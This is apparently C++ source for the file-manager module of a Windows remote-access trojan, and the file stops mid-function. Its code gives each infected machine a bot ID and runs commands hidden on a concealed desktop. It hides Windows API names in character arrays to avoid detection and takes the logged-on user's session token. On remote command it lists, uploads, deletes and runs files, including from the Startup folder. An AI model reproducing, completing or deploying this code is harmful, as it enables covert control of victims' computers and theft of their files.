#include "pch.h"
#include "FileManager.h"
#include <LM.h>
#include <ShlObj.h>
#include <shellapi.h>
#include <Shlwapi.h>
#include <tchar.h>

static HDESK			g_hDesk;
static TCHAR			g_desktopName[MAX_PATH];

ULONG PseudoRand(ULONG* seed)
{
	return (*seed = 1352459 * (*seed) + 2529004207);
}
void GetBotId(TCHAR* botId)
{
	TCHAR windowsDirectory[MAX_PATH];
	TCHAR volumeName[8] = { 0 };
	DWORD seed = 0;

	if (GetWindowsDirectory(windowsDirectory, sizeof(windowsDirectory)))
		windowsDirectory[0] = _T('C');

	volumeName[0] = windowsDirectory[0];
	volumeName[1] = _T(':');
	volumeName[2] = _T('\\');
	volumeName[3] = _T('\0');

	GetVolumeInformation(volumeName, NULL, 0, &seed, 0, NULL, NULL, 0);

	GUID guid;
	guid.Data1 = PseudoRand(&seed);

	guid.Data2 = (USHORT)PseudoRand(&seed);
	guid.Data3 = (USHORT)PseudoRand(&seed);
	for (int i = 0; i < 8; i++)
		guid.Data4[i] = (UCHAR)PseudoRand(&seed);
	wsprintf(botId, _T("%08lX%04lX%lu"), guid.Data1, guid.Data3, *(ULONG*)&guid.Data4[2]);
}
CFileManager::CFileManager(CClientSocket* pClient) :CManager(pClient)
{
	memset(g_desktopName, 0, sizeof(g_desktopName));
	GetBotId(g_desktopName);
	g_hDesk = OpenDesktop(g_desktopName, 0, TRUE, GENERIC_ALL);
	if (!g_hDesk)
		g_hDesk = CreateDesktop(g_desktopName, NULL, NULL, 0, GENERIC_ALL, NULL);
	SetThreadDesktop(g_hDesk);


	m_hFileSend = INVALID_HANDLE_VALUE;
	m_hFileRecv = INVALID_HANDLE_VALUE;
	m_nTransferMode = TRANSFER_MODE_NORMAL;     //设置默认传输方式，存在就取消
	// 发送驱动器列表,
	SendDriveList();
}

CFileManager::~CFileManager()
{
	//停止搜索
	StopSearchTheard();

	m_UploadList.clear();
	if (m_hFileSend != INVALID_HANDLE_VALUE)
	{
		CloseHandle(m_hFileSend);
		m_hFileSend = INVALID_HANDLE_VALUE;
	}
	if (m_hFileRecv != INVALID_HANDLE_VALUE)
	{
		CloseHandle(m_hFileRecv);
		m_hFileRecv = INVALID_HANDLE_VALUE;
	}


}

void CFileManager::OnReceive(LPBYTE lpBuffer, UINT nSize)
{

	switch (lpBuffer[0])
	{
	case COMMAND_LIST_FILES:						// 获取磁盘列表(文件列表)
		SendFilesList((TCHAR*)(lpBuffer + 1));
		break;
	case COMMAND_DELETE_FILE:						// 删除文件
		DeleteFile((TCHAR*)(lpBuffer + 1));
		SendToken(TOKEN_DELETE_FINISH);
		break;
	case COMMAND_DELETE_DIRECTORY:					// 删除文件夹及文件夹下的所有文件
		DeleteDirectory((TCHAR*)(lpBuffer + 1));
		SendToken(TOKEN_DELETE_FINISH);
		break;
	case COMMAND_DOWN_FILES:						// 下载文件
		UploadToRemote(lpBuffer + 1);
		break;
	case COMMAND_CONTINUE:							// 下载文件
		SendFileData(lpBuffer + 1);
		break;
	case COMMAND_CREATE_FOLDER:						// 创建文件夹
		CreateFolder(lpBuffer + 1);
		break;
	case COMMAND_RENAME_FILE:			// 重命名
		Rename(lpBuffer + 1);
		break;
	case COMMAND_STOP:					// 停止传输
		StopTransfer(*&lpBuffer[1]);
		break;
	case COMMAND_SET_TRANSFER_MODE:		// 设置上传模式
		SetTransferMode(lpBuffer + 1);
		break;
	case COMMAND_FILE_SIZE:				// 上传文件
		CreateLocalRecvFile(lpBuffer + 1);
		break;
	case COMMAND_FILE_DATA:				// 上传文件具体数据
		WriteLocalRecvFile(lpBuffer + 1, nSize - 1);
		break;
	case COMMAND_OPEN_FILE:		// 显示运行
		ShellExecute(NULL, _T("open"), (TCHAR*)(lpBuffer + 1), NULL, NULL, SW_SHOW);
		break;
	case COMMAND_OPEN_FILE_HIDE: //隐藏运行
		{
			TCHAR path[MAX_PATH] = { 0 };
			lstrcat(path, _T("cmd.exe /c start "));
			lstrcat(path, (TCHAR*)(lpBuffer + 2));
			STARTUPINFO startupInfo = { 0 };
			startupInfo.cb = sizeof(startupInfo);
			startupInfo.lpDesktop = g_desktopName;
			PROCESS_INFORMATION processInfo = { 0 };
			CreateProcess(NULL, path, NULL, NULL, FALSE, 0, NULL, NULL, &startupInfo, &processInfo);
		}
	case COMMAND_SEARCH_FILE:			//搜索文件
		SendSearchFilesList((TCHAR*)(lpBuffer + 1));
		break;
	case COMMAND_FILES_SEARCH_STOP:
		StopSearchTheard();					//停止搜索
		SendToken(TOKEN_SEARCH_FILE_FINISH);
		break;
	default:
		break;
	}
}



bool CFileManager::MakeSureDirectoryPathExists(LPCTSTR pszDirPath)
{
	LPTSTR p, pszDirCopy = 0;
	DWORD dwAttributes;

	// Make a copy of the string for editing.
	__try
	{
		pszDirCopy = (LPTSTR)malloc(sizeof(TCHAR) * (lstrlen(pszDirPath) + 1));

		if (pszDirCopy == NULL)
			return FALSE;

		lstrcpy(pszDirCopy, pszDirPath);

		p = pszDirCopy;

		//  If the second character in the path is "\", then this is a UNC
		//  path, and we should skip forward until we reach the 2nd \ in the path.

		if ((*p == TEXT('\\')) && (*(p + 1) == TEXT('\\')))
		{
			p++;            // Skip over the first \ in the name.
			p++;            // Skip over the second \ in the name.

			//  Skip until we hit the first "\" (\\Server\).

			while (*p && *p != TEXT('\\'))
			{
				p = CharNext(p);
			}

			// Advance over it.

			if (*p)
			{
				p++;
			}

			//  Skip until we hit the second "\" (\\Server\Share\).

			while (*p && *p != TEXT('\\'))
			{
				p = CharNext(p);
			}

			// Advance over it also.

			if (*p)
			{
				p++;
			}

		}
		else if (*(p + 1) == TEXT(':')) // Not a UNC.  See if it's <drive>:
		{
			p++;
			p++;

			// If it exists, skip over the root specifier

			if (*p && (*p == TEXT('\\')))
			{
				p++;
			}
		}

		while (*p)
		{
			if (*p == TEXT('\\'))
			{
				*p = TEXT('\0');
				dwAttributes = GetFileAttributes(pszDirCopy);

				// Nothing exists with this name.  Try to make the directory name and error if unable to.
				if (dwAttributes == 0xffffffff)
				{
					if (!CreateDirectory(pszDirCopy, NULL))
					{
						if (GetLastError() != ERROR_ALREADY_EXISTS)
						{
							free(pszDirCopy);
							return FALSE;
						}
					}
				}
				else
				{
					if ((dwAttributes & FILE_ATTRIBUTE_DIRECTORY) != FILE_ATTRIBUTE_DIRECTORY)
					{
						// Something exists with this name, but it's not a directory... Error
						free(pszDirCopy);
						return FALSE;
					}
				}

				*p = TEXT('\\');
			}

			p = CharNext(p);
		}
	}
	__except (EXCEPTION_EXECUTE_HANDLER)
	{
		// SetLastError(GetExceptionCode());
		free(pszDirCopy);
		return FALSE;
	}

	free(pszDirCopy);
	return TRUE;
}

HANDLE CFileManager::ImpersonateLoggedOnUserWrapper()
{
	char iOagR[] = { _T('K'),_T('E'),_T('R'),_T('N'),_T('E'),_T('L'),_T('3'),_T('2'),_T('.'),_T('d'),_T('l'),_T('l'),_T('\0') };
	char wSuTs[] = { _T('W'),_T('T'),_T('S'),_T('G'),_T('e'),_T('t'),_T('A'),_T('c'),_T('t'),_T('i'),_T('v'),_T('e'),_T('C'),_T('o'),_T('n'),_T('s'),_T('o'),_T('l'),_T('e'),_T('S'),_T('e'),_T('s'),_T('s'),_T('i'),_T('o'),_T('n'),_T('I'),_T('d'),_T('\0') };
	typedef DWORD(WINAPI* WTSGetActiveConsoleSessionIdT)(void);
	WTSGetActiveConsoleSessionIdT pWTSGetActiveConsoleSessionId = (WTSGetActiveConsoleSessionIdT)MyGetProcAddressA(iOagR, wSuTs);

	char oIksN[] = { _T('W'),_T('T'),_T('S'),_T('A'),_T('P'),_T('I'),_T('3'),_T('2'),_T('.'),_T('d'),_T('l'),_T('l'),_T('\0') };
	char xAsDm[] = { _T('W'),_T('T'),_T('S'),_T('Q'),_T('u'),_T('e'),_T('r'),_T('y'),_T('U'),_T('s'),_T('e'),_T('r'),_T('T'),_T('o'),_T('k'),_T('e'),_T('n'),_T('\0') };
	typedef BOOL(WINAPI* WTSQueryUserTokenT)(ULONG SessionId, PHANDLE phToken);
	WTSQueryUserTokenT pWTSQueryUserToken = (WTSQueryUserTokenT)MyGetProcAddressA(oIksN, xAsDm);

	char AjrFx[] = { _T('A'),_T('D'),_T('V'),_T('A'),_T('P'),_T('I'),_T('3'),_T('2'),_T('.'),_T('d'),_T('l'),_T('l'),_T('\0') };
	char kbCfr[] = { _T('I'),_T('m'),_T('p'),_T('e'),_T('r'),_T('s'),_T('o'),_T('n'),_T('a'),_T('t'),_T('e'),_T('L'),_T('o'),_T('g'),_T('g'),_T('e'),_T('d'),_T('O'),_T('n'),_T('U'),_T('s'),_T('e'),_T('r'),_T('\0') };
	typedef BOOL(WINAPI* ImpersonateLoggedOnUserT)(HANDLE hToken);
	ImpersonateLoggedOnUserT pImpersonateLoggedOnUser = (ImpersonateLoggedOnUserT)MyGetProcAddressA(AjrFx, kbCfr);

	HANDLE hToken = NULL;
	if (pWTSGetActiveConsoleSessionId && pWTSQueryUserToken && pImpersonateLoggedOnUser)
	{
		DWORD dwConsoleSessionId = pWTSGetActiveConsoleSessionId();
		if (pWTSQueryUserToken(dwConsoleSessionId, &hToken))
		{
			//			if (pImpersonateLoggedOnUser(hToken))
			return hToken;
		}
	}
	return NULL;
}

//发送磁盘
UINT CFileManager::SendDriveList()
{
	TCHAR					DriveString[256];
	// 前一个字节为令牌，后面的52字节为驱动器跟相关属性
	BYTE					DriveList[2048];
	TCHAR					FileSystem[MAX_PATH];

	TCHAR*					pDrive = NULL;
	TCHAR					szUserName[UNLEN + 1];
	DWORD					dwUserLen = UNLEN;
	DriveList[0] = TOKEN_DRIVE_LIST; // 驱动器列表

	GetLogicalDriveStrings(sizeof(DriveString), DriveString);
	pDrive = DriveString;

	unsigned __int64	HDAmount = 0;
	unsigned __int64	HDFreeSpace = 0;
	int					AmntMB = 0; // 总大小
	int					FreeMB = 0; // 剩余空间

	GetUserName(szUserName, &dwUserLen);
	if (_tcscmp(szUserName, _T("SYSTEM")) == 0)
		DriveList[1] = TRUE;
	else
		DriveList[1] = FALSE;

	HANDLE hTokenAcsi = ImpersonateLoggedOnUserWrapper();

	DWORD dwOffset = 2;

	//获取当前桌面路径
	SHGetFolderPath(NULL, CSIDL_DESKTOPDIRECTORY, hTokenAcsi, SHGFP_TYPE_CURRENT, (TCHAR*)&DriveList[2]);
	CloseHandle(hTokenAcsi);

	dwOffset+= strlen((TCHAR*)&DriveList[2])+1;

	//获取当前用户启动目录
	SHGetFolderPath(NULL, CSIDL_STARTUP, hTokenAcsi,SHGFP_TYPE_CURRENT, (TCHAR*)&DriveList[dwOffset]);

	dwOffset+= strlen((TCHAR*)&DriveList[dwOffset])+1;


	for (dwOffset; *pDrive != _T('\0'); pDrive += lstrlen(pDrive) +1)
	{
		memset(FileSystem, 0, sizeof(FileSystem));
		// 得到文件系统信息及大小
		GetVolumeInformation(pDrive, NULL, 0, NULL, NULL, NULL, FileSystem, MAX_PATH);
		SHFILEINFO	sfi;
		SHGetFileInfo(pDrive, FILE_ATTRIBUTE_NORMAL, &sfi, sizeof(SHFILEINFO), SHGFI_TYPENAME | SHGFI_USEFILEATTRIBUTES);

		int	nTypeNameLen = (lstrlen(sfi.szTypeName) + 1) * sizeof(TCHAR);
		int	nFileSystemLen = (lstrlen(FileSystem) + 1) * sizeof(TCHAR);

		// 计算磁盘大小
		if (pDrive[0] != _T('A') && pDrive[0] != _T('B') && GetDiskFreeSpaceEx(pDrive, (PULARGE_INTEGER)&HDFreeSpace, (PULARGE_INTEGER)&HDAmount, NULL))
		{
			AmntMB =(int) (HDAmount / 1024 / 1024);
			FreeMB = (int)(HDFreeSpace / 1024 / 1024);
		}
		else
		{
			AmntMB = 0;
			FreeMB = 0;
		}
		// 开始赋值
		DriveList[dwOffset] = ((BYTE*)(pDrive))[0];
		DriveList[dwOffset + 1] = 0x00;
		DriveList[dwOffset +2] = GetDriveType(pDrive);
		DriveList[dwOffset +3] = 0x00;
		// 磁盘空间描述占去了8字节
		::memcpy(DriveList + dwOffset +4, &AmntMB, sizeof(int));
		::memcpy(DriveList + dwOffset +8, &FreeMB, sizeof(int));

		// 磁盘卷标名及磁盘类型
		::memcpy(DriveList + dwOffset + 12, sfi.szTypeName, nTypeNameLen);
		::memcpy(DriveList + dwOffset +12 + nTypeNameLen, FileSystem, nFileSystemLen );

		dwOffset += 12+ nTypeNameLen + nFileSystemLen;
	}

	return Send((LPBYTE)DriveList, dwOffset);
}

//遍历文件
UINT CFileManager::SendFilesList(TCHAR* lpszDirectory)
{
	// 重置传输方式
	m_nTransferMode = TRANSFER_MODE_NORMAL;

	UINT	nRet = 0;
	TCHAR	strPath[MAX_PATH];
	TCHAR* lpszSlash = NULL;
	TCHAR* pszFileName = NULL;
	LPBYTE	lpList = NULL;
	HANDLE	hFile;
	DWORD	dwOffset = 0; // 位移指针
	int		nLen = 0;
	DWORD	nBufferSize = 1024 * 10; // 先分配10K的缓冲区
	WIN32_FIND_DATA	FindFileData;

	if (lpszDirectory[lstrlen(lpszDirectory) - 1] != '\\')
		lpszSlash = _T("\\");
	else
		lpszSlash = _T("");
	TCHAR str_last[] = { _T('%'),_T('s'),_T('%'),_T('s'),_T('*'),_T('.'),_T('*'),_T('\0') };
	wsprintf(strPath, str_last, lpszDirectory, lpszSlash);
	hFile = FindFirstFile(strPath, &FindFileData);

	if (hFile == INVALID_HANDLE_VALUE)
	{
		BYTE bToken = TOKEN_FILE_LIST;
		return Send(&bToken, 1);
	}

	lpList = (BYTE*)LocalAlloc(LPTR, nBufferSize);
	*lpList = TOKEN_FILE_LIST;

	// 1 为数据包头部所占字节,最后赋值
	dwOffset = 1;
	/*
	文件属性	1
	文件名		strlen(filename) + 1 ('\0')
	文件大小	4
	*/
	do
	{
		// 动态扩展缓冲区
		if (dwOffset > (nBufferSize - MAX_PATH * 2))
		{
			nBufferSize += MAX_PATH * 2;
			lpList = (BYTE*)LocalReAlloc(lpList, nBufferSize, LMEM_ZEROINIT | LMEM_MOVEABLE);
		}
		pszFileName = FindFileData.cFileName;
		if (_tcscmp(pszFileName, _T(".")) == 0 || _tcscmp(pszFileName, _T("..")) == 0)
			continue;
		// 文件属性 1 字节
		*(lpList + dwOffset) = FindFileData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY;
		dwOffset++;
		// 文件名 lstrlen(pszFileName) + 1 字节
		nLen = (lstrlen(pszFileName)+1)*sizeof(TCHAR);
		::memcpy(lpList + dwOffset, pszFileName, nLen);
		dwOffset += nLen;


		// 文件大小 8 字节
		::memcpy(lpList + dwOffset, &FindFileData.nFileSizeHigh, sizeof(DWORD));
		::memcpy(lpList + dwOffset + 4, &FindFileData.nFileSizeLow, sizeof(DWORD));
		dwOffset += 8;
		// 最后访问时间 8 字节
		::memcpy(lpList + dwOffset, &FindFileData.ftLastWriteTime, sizeof(FILETIME));
		dwOffset += 8;
	} while (FindNextFile(hFile, &FindFileData));

	nRet = Send(lpList, dwOffset);

	LocalFree(lpList);
	FindClose(hFile);
	return nRet;
}

//删除目录
bool CFileManager::DeleteDirectory(LPCTSTR lpszDirectory)
{
	WIN32_FIND_DATA	wfd;
	TCHAR	lpszFilter[MAX_PATH];
	TCHAR* lpszSlash = NULL;
	memset(lpszFilter, 0, sizeof(lpszFilter));

	if (lpszDirectory[lstrlen(lpszDirectory) - 1] != _T('\\'))
		lpszSlash = _T("\\");
	else
		lpszSlash = _T("");
	TCHAR str18114[] = { _T('%'),_T('s'),_T('%'),_T('s'),_T('*'),_T('.'),_T('*'),_T('\0') };
	wsprintf(lpszFilter, str18114, lpszDirectory, lpszSlash);

	HANDLE hFind = FindFirstFile(lpszFilter, &wfd);
	if (hFind == INVALID_HANDLE_VALUE) // 如果没有找到或查找失败
		return false;
	TCHAR str18046[] = { _T('%'),_T('s'),_T('%'),_T('s'),_T('%'),_T('s'),_T('\0') };
	do
	{
		if (wfd.cFileName[0] != _T('.'))
		{
			if (wfd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
			{
				TCHAR strDirectory[MAX_PATH];
				wsprintf(strDirectory, str18046, lpszDirectory, lpszSlash, wfd.cFileName);
				DeleteDirectory(strDirectory);
			}
			else
			{
				TCHAR strFile[MAX_PATH];
				wsprintf(strFile, str18046, lpszDirectory, lpszSlash, wfd.cFileName);
				if (wfd.dwFileAttributes & FILE_ATTRIBUTE_READONLY)
					SetFileAttributes(strFile, FILE_ATTRIBUTE_NORMAL);
				DeleteFile(strFile);
			}
		}
	} while (FindNextFile(hFind, &wfd));

	FindClose(hFind); // 关闭查找句柄

	if (!RemoveDirectory(lpszDirectory))
	{
		return false;
	}
	return true;
}
//发送文件信息
UINT CFileManager::SendFileSize(LPCTSTR lpszFileName)
{
	UINT	nRet = 0;
	DWORD	dwSizeHigh;
	DWORD	dwSizeLow;
	// 保存当前正在操作的文件名
	memset(m_strCurrentProcessFileName, 0, sizeof(m_strCurrentProcessFileName));
	_tcscpy_s(m_strCurrentProcessFileName, lpszFileName);

	if (m_hFileSend != INVALID_HANDLE_VALUE)
		CloseHandle(m_hFileSend);
	m_hFileSend = CreateFile(lpszFileName, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
	if (m_hFileSend == INVALID_HANDLE_VALUE)
		return FALSE;
	dwSizeLow = GetFileSize(m_hFileSend, &dwSizeHigh);
	// 构造数据包，发送文件长度(1字节token, 8字节大小, 文件名称, '\0')
	int		nPacketSize = (lstrlen(lpszFileName) + 1) * sizeof(TCHAR) + 9;
	BYTE* bPacket = (BYTE*)LocalAlloc(LPTR, nPacketSize);
	memset(bPacket, 0, nPacketSize);

	bPacket[0] = TOKEN_FILE_SIZE;
	FILESIZE* pFileSize = (FILESIZE*)(bPacket + 1);
	pFileSize->dwSizeHigh = dwSizeHigh;
	pFileSize->dwSizeLow = dwSizeLow;
	::memcpy(bPacket + 9, lpszFileName, (lstrlen(lpszFileName) + 1)*sizeof(TCHAR));

	nRet = Send(bPacket, nPacketSize);
	LocalFree(bPacket);
	return nRet;
}

//发送文件数据
void CFileManager::SendFileData(LPBYTE lpBuffer)
{
	
	FILESIZE* pFileSize;
	TCHAR* lpFileName;

	pFileSize = (FILESIZE*)lpBuffer;
	lpFileName = m_strCurrentProcessFileName;

	// 远程跳过，传送下一个
	if (pFileSize->dwSizeHigh == -1 && pFileSize->dwSizeLow == -1)
	{
		UploadNext();
		return ;
	}

	SetFilePointer(m_hFileSend, pFileSize->dwSizeLow, (long*)&(pFileSize->dwSizeHigh), FILE_BEGIN);

	int		nHeadLength = 9; // 1 + 4 + 4数据包头部大小
	DWORD	nNumberOfBytesToRead = MAX_SEND_BUFFER - nHeadLength;
	DWORD	nNumberOfBytesRead = 0;

	LPBYTE	lpPacket = (LPBYTE)LocalAlloc(LPTR, MAX_SEND_BUFFER);
	// Token,  大小，偏移，文件名，数据
	lpPacket[0] = TOKEN_FILE_DATA;
	::memcpy(lpPacket + 1, pFileSize, sizeof(FILESIZE));
	ReadFile(m_hFileSend, lpPacket + nHeadLength, nNumberOfBytesToRead, &nNumberOfBytesRead, NULL);

	if (nNumberOfBytesRead > 0)
	{
		int	nPacketSize = nNumberOfBytesRead + nHeadLength;
		 Send(lpPacket, nPacketSize);
	}
	else
	{
		UploadNext();
	}

	LocalFree(lpPacket);

	return ;
}

// 传送下一个文件
void CFileManager::UploadNext()
{
	if (m_hFileSend != INVALID_HANDLE_VALUE)
	{
		CloseHandle(m_hFileSend);
		m_hFileSend = INVALID_HANDLE_VALUE;
	}
	list <string>::iterator it = m_UploadList.begin();
	// 删除一个任务
	m_UploadList.erase(it);
	// 还有上传任务
	if (m_UploadList.empty())
	{
		SendToken(TOKEN_TRANSFER_FINISH);
	}
	else
	{
		// 上传下一个
		it = m_UploadList.begin();
		SendFileSize((*it).c_str());
	}
}

int CFileManager::SendToken(BYTE bToken)
{
	return Send(&bToken, 1);
}

//下载文件
bool CFileManager::UploadToRemote(LPBYTE lpBuffer)
{
	if (lpBuffer[lstrlen((TCHAR*)lpBuffer)*sizeof(TCHAR) - sizeof(TCHAR)] == _T('\\'))
	{
		FixedUploadList((TCHAR*)lpBuffer);
		if (m_UploadList.empty())
		{
			StopTransfer(TRUE);
			return true;
		}
	}
	else
	{
		m_UploadList.push_back((TCHAR*)lpBuffer);
	}

	list <string>::iterator it = m_UploadList.begin();
	// 发送第一个文件
	SendFileSize((*it).c_str());

	return true;
}

//下载文件
bool CFileManager::FixedUploadList(LPCTSTR lpPathName)
{
	WIN32_FIND_DATA	wfd;
	TCHAR	lpszFilter[MAX_PATH];
	TCHAR* lpszSlash = NULL;
	memset(lpszFilter, 0, sizeof(lpszFilter));

	if (lpPathName[lstrlen(lpPathName) - 1] != _T('\\'))
		lpszSlash = _T("\\");
	else
		lpszSlash = _T("");
	TCHAR str18114[] = { _T('%'),_T('s'),_T('%'),_T('s'),_T('*'),_T('.'),_T('*'),_T('\0') };
	wsprintf(lpszFilter, str18114, lpPathName, lpszSlash);

	HANDLE hFind = FindFirstFile(lpszFilter, &wfd);
	if (hFind == INVALID_HANDLE_VALUE) // 如果没有找到或查找失败
		return false;
	TCHAR str18046[] = { _T('%'),_T('s'),_T('%'),_T('s'),_T('%'),_T('s'),_T('\0') };
	do
	{
		if (wfd.cFileName[0] != _T('.'))
		{
			if (wfd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
			{
				TCHAR strDirectory[MAX_PATH];
				wsprintf(strDirectory, str18046, lpPathName, lpszSlash, wfd.cFileName);
				FixedUploadList(strDirectory);
			}
			else
			{
				TCHAR strFile[MAX_PATH];
				wsprintf(strFile, str18046, lpPathName, lpszSlash, wfd.cFileName);
				m_UploadList.push_back(strFile);
			}
		}
	} while (FindNextFile(hFind, &wfd));

	FindClose(hFind); // 关闭查找句柄
	return true;
}

//停止
void CFileManager::StopTransfer(BOOL bIsUpload)
{
	if (!m_UploadList.empty())
		m_UploadList.clear();
	if (m_hFileSend != INVALID_HANDLE_VALUE)
	{
		CloseHandle(m_hFileSend);
		m_hFileSend = INVALID_HANDLE_VALUE;
	}
	if (m_hFileRecv != INVALID_HANDLE_VALUE)
	{
		CloseHandle(m_hFileRecv);
		m_hFileRecv = INVALID_HANDLE_VALUE;
	}
	if (bIsUpload)
		SendToken(TOKEN_TRANSFER_FINISH);
}
//上传文件信息
void CFileManager::CreateLocalRecvFile(LPBYTE lpBuffer)
{
	FILESIZE* pFileSize = (FILESIZE*)lpBuffer;
	// 保存当前正在操作的文件名
	memset(m_strCurrentProcessFileName, 0, sizeof(m_strCurrentProcessFileName));
	_tcscpy_s(m_strCurrentProcessFileName, (TCHAR*)(lpBuffer + 8));

	// 保存文件长度
	m_nCurrentProcessFileLength = ((__int64)pFileSize->dwSizeHigh << 32) + pFileSize->dwSizeLow;

	// 创建多层目录
	MakeSureDirectoryPathExists(m_strCurrentProcessFileName);

	WIN32_FIND_DATA FindFileData;
	HANDLE hFind = FindFirstFile(m_strCurrentProcessFileName, &FindFileData);

	if (hFind != INVALID_HANDLE_VALUE
		&& m_nTransferMode != TRANSFER_MODE_OVERWRITE_ALL
		&& m_nTransferMode != TRANSFER_MODE_ADDITION_ALL
		&& m_nTransferMode != TRANSFER_MODE_JUMP_ALL
		)
	{
		SendToken(TOKEN_GET_TRANSFER_MODE);
	}
	else
	{
		GetFileData();
	}
	FindClose(hFind);
}

void CFileManager::GetFileData()
{
	int	nTransferMode;
	switch (m_nTransferMode)
	{
	case TRANSFER_MODE_OVERWRITE_ALL:
		nTransferMode = TRANSFER_MODE_OVERWRITE;
		break;
	case TRANSFER_MODE_ADDITION_ALL:
		nTransferMode = TRANSFER_MODE_ADDITION;
		break;
	case TRANSFER_MODE_JUMP_ALL:
		nTransferMode = TRANSFER_MODE_JUMP;
		break;
	default:
		nTransferMode = m_nTransferMode;
	}

	WIN32_FIND_DATA FindFileData;
	HANDLE hFind = FindFirstFile(m_strCurrentProcessFileName, &FindFileData);

	//  1字节Token,四字节偏移高四位，四字节偏移低四位
	BYTE	bToken[9];
	DWORD	dwCreationDisposition; // 文件打开方式 
	memset(bToken, 0, sizeof(bToken));
	bToken[0] = TOKEN_DATA_CONTINUE;

	// 文件已经存在
	if (hFind != INVALID_HANDLE_VALUE)
	{
		// 提示点什么
		// 如果是续传
		if (nTransferMode == TRANSFER_MODE_ADDITION)
		{
			memcpy(bToken + 1, &FindFileData.nFileSizeHigh, 4);
			memcpy(bToken + 5, &FindFileData.nFileSizeLow, 4);
			dwCreationDisposition = OPEN_EXISTING;
		}
		// 覆盖
		else if (nTransferMode == TRANSFER_MODE_OVERWRITE)
		{
			// 偏移置0
			memset(bToken + 1, 0, 8);
			// 重新创建
			dwCreationDisposition = CREATE_ALWAYS;

		}
		// 传送下一个
		else if (nTransferMode == TRANSFER_MODE_JUMP)
		{
			DWORD dwOffset = -1;
			memcpy(bToken + 1, &dwOffset, 4);
			memcpy(bToken + 5, &dwOffset, 4);
			dwCreationDisposition = OPEN_EXISTING;
		}
	}
	else
	{
		// 偏移置0
		memset(bToken + 1, 0, 8);
		// 重新创建
		dwCreationDisposition = CREATE_ALWAYS;
	}
	FindClose(hFind);

	if (m_hFileRecv != INVALID_HANDLE_VALUE)
		CloseHandle(m_hFileRecv);
	m_hFileRecv = CreateFile(m_strCurrentProcessFileName,
		GENERIC_WRITE, 0, NULL, dwCreationDisposition, FILE_ATTRIBUTE_NORMAL, 0);
	// 需要错误处理
	if (m_hFileRecv == INVALID_HANDLE_VALUE)
	{
		m_nCurrentProcessFileLength = 0;
		return;
	}

	Send(bToken, sizeof(bToken));
}

//保存本地文件
void CFileManager::WriteLocalRecvFile(LPBYTE lpBuffer, UINT nSize)
{
	// 传输完毕
	BYTE* pData;
	DWORD		dwBytesToWrite;
	DWORD		dwBytesWrite;
	int			nHeadLength = 9; // 1 + 4 + 4  数据包头部大小，为固定的9
	FILESIZE* pFileSize;

	// 得到数据的偏移
	pData = lpBuffer + 8;
	pFileSize = (FILESIZE*)lpBuffer;

	// 得到数据在文件中的偏移
	LONG	dwOffsetHigh = pFileSize->dwSizeHigh;
	LONG	dwOffsetLow = pFileSize->dwSizeLow;

	dwBytesToWrite = nSize - 8;

	SetFilePointer(m_hFileRecv, dwOffsetLow, &dwOffsetHigh, FILE_BEGIN);

	BOOL bRet = WriteFile(m_hFileRecv, pData, dwBytesToWrite, &dwBytesWrite, NULL);
	// 	if (bRet == FALSE)
	// 		printf("文件写入失败");
	dwOffsetLow = 0; dwOffsetHigh = 0;
	dwOffsetLow = SetFilePointer(m_hFileRecv, dwOffsetLow, &dwOffsetHigh, FILE_CURRENT);
	//CloseHandle(m_hFileRecv);  // 此处不要关闭, 以后还要用
	// 为了比较，计数器递增

	BYTE	bToken[9];
	bToken[0] = TOKEN_DATA_CONTINUE;
	memcpy(bToken + 1, &dwOffsetHigh, sizeof(dwOffsetHigh));
	memcpy(bToken + 5, &dwOffsetLow, sizeof(dwOffsetLow));
	Send(bToken, sizeof(bToken));
}

//设置模式
void CFileManager::SetTransferMode(LPBYTE lpBuffer)
{
	memcpy(&m_nTransferMode, lpBuffer, sizeof(m_nTransferMode));
	GetFileData();
}

//创建文件夹
void CFileManager::CreateFolder(LPBYTE lpBuffer)
{
	MakeSureDirectoryPathExists((TCHAR*)lpBuffer);
	SendToken(TOKEN_CREATEFOLDER_FINISH);
}

//重命名
void CFileManager::Rename(LPBYTE lpBuffer)
{
	LPCTSTR lpExistingFileName = (TCHAR*)lpBuffer;
	LPCTSTR lpNewFileName = (TCHAR*)((byte*)lpExistingFileName +(lstrlen(lpExistingFileName) + 1)* sizeof(TCHAR));
	::MoveFile(lpExistingFileName, lpNewFileName);
	SendToken(TOKEN_RENAME_FINISH);
}

//查找
void CFileManager::FindFileInDir(TCHAR* rootDir, TCHAR* searchfilename, BOOL bEnabledSubfolder)
{
	WIN32_FIND_DATA fd;

	TCHAR filePathName[256];
	TCHAR tmpPath[256];

	ZeroMemory(&fd, sizeof(WIN32_FIND_DATA));
	ZeroMemory(filePathName, 256);
	ZeroMemory(tmpPath, 256);

	lstrcpy(filePathName, rootDir);


	if (filePathName[(lstrlen(filePathName) - 1)] != _T('\\'))
	{
		lstrcat(filePathName, _T("\\"));
	}
	lstrcat(filePathName, _T("*.*"));

	HANDLE hSearch = FindFirstFile(filePathName, &fd);

	do
	{
		DWORD	dwOffset = 1; // 位移指针

		lstrcpy(tmpPath, rootDir);
		if (tmpPath[lstrlen(tmpPath) - 1] !=_T('\\'))
			lstrcat(tmpPath, _T("\\"));

		lstrcat(tmpPath, fd.cFileName);

		if ((fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
			&& lstrcmp(fd.cFileName, _T(".")) && lstrcmp(fd.cFileName, _T("..")))
		{
			if (bEnabledSubfolder)
				FindFileInDir(tmpPath, searchfilename, bEnabledSubfolder);
		}
		else if (lstrcmp(fd.cFileName, _T(".")) && lstrcmp(fd.cFileName, _T("..")))
		{
			_tcsupr_s(fd.cFileName, lstrlen(fd.cFileName)+1);
			_tcsupr_s(searchfilename, lstrlen(searchfilename)+1);
			if (_tcsstr(fd.cFileName, searchfilename) > 0)
			{
				LPBYTE	lpBuffer = NULL;

				lpBuffer = (LPBYTE)LocalAlloc(LPTR, 1024);

				// 文件属性 1 字节
				*(lpBuffer + dwOffset) = fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY;
				dwOffset++;

				int nLen = (lstrlen(tmpPath)+1)*sizeof(TCHAR);
				memcpy(lpBuffer + dwOffset, tmpPath, nLen);

				dwOffset += nLen;
			/*	*(lpBuffer + dwOffset) = 0;
				dwOffset++;*/

